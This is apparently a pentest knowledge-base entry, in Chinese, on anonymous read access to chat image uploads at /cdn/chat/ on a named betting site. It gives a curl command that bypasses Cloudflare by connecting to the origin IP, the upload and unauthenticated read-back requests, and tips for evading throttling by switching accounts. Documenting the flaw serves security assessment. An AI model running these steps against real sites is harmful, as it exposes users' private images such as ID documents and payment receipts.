# 客服聊天附件目录 /cdn/chat/ 单文件零鉴权匿名可读

## 前置条件
- 任一已登录账号即可产生一次上传（只需拿到服务端返回的文件名）。
- 读取侧**不需要任何账号**：只凭文件名即可。
- 已知源站 IP 时直连绕 Cloudflare：`curl --noproxy '*' --resolve il-bet.com:443:<ORIGIN_IP>`（或 `https://<ORIGIN_IP>` + `Host: il-bet.com`）。

## 1. 上传并取得真实落盘路径
```http
POST /services/v1/livechat HTTP/1.1
Host: <target>
Cookie: <own session>
Content-Type: multipart/form-data; boundary=----X

------X
Content-Disposition: form-data; name="action"

send
------X
Content-Disposition: form-data; name="content"

probe-<random>
------X
Content-Disposition: form-data; name="image"; filename="base.png"
Content-Type: image/png

<真实 2x2 PNG 字节>
------X--
```
响应：
```json
HTTP/1.1 200 OK
{"status":true,"key":"chat_sent","message":"Message sent.","can_send":false,
 "file":"cdn/chat/111926af35b83990b86.38185605.png"}
```
文件名形态：随机串 + `.` + 8 位数字 + 服务端按内容类型强制决定的扩展名。

## 2. 匿名回读（核心判据）
```http
GET /cdn/chat/<返回的随机名>.png HTTP/1.1
Host: <target>
（无 Cookie、无 Referer、无 Authorization）
```
响应：
```
HTTP/1.1 200 OK
Content-Type: image/png
Content-Length: 73
Server: Apache
<原 PNG 字节>
```
即：不需要登录态、不需要 Referer 校验，静态直出原图 ⇒ 访问控制缺失。

## 3. 对照组（排除"整目录本就公开"的误判）
```
GET /cdn/chat/   → 403 Forbidden (358B)
```
说明 `.htaccess` 只做了目录索引禁用（`Options -Indexes`），并没有对单文件加 `Require`/鉴权。**目录 403 ≠ 文件受保护**，必须逐文件验证。

## 4. 同面阴性（避免过度定级）
- `filename=probe.php` + 真实 PNG 内容 → 服务端强制改为图片扩展名。
- PHP / SVG / HTML 等非图片内容 → `{"key":"file_invalid"}`。
⇒ 不可执行、不可路径穿越、不能升级为存储型 XSS。

## 5. 影响与定级
- 任何掌握文件名的一方都能读取他人与客服互传的图片；对含证件、收款凭证、充值截图的站点属实质隐私暴露面。
- 文件名随机、熵约 `2^64`，不可枚举 ⇒ 定 low。
- 若聊天图片用于 KYC/工单，应按 PII 处理流程升级评估。

## 6. 常见失败原因
- 未登录上传 → 401 / 重定向登录。
- 只测 `GET /cdn/chat/` 得到 403 就判定"文件受保护" → 假阴性，必须匿名 GET 单个真实文件。
- 直连源站被拒 → 先确认源站 IP，并保持 SNI/URL 为真实域名。
- 上传被发送节流拦截 → 换账号或等窗口。

## 7. 关联
- 同族"上传后静态目录零鉴权"模式可参考 kb#685（tg-game-api /uploads/deposits/）；本条是聊天附件、目录仅禁列举，判定要点相同。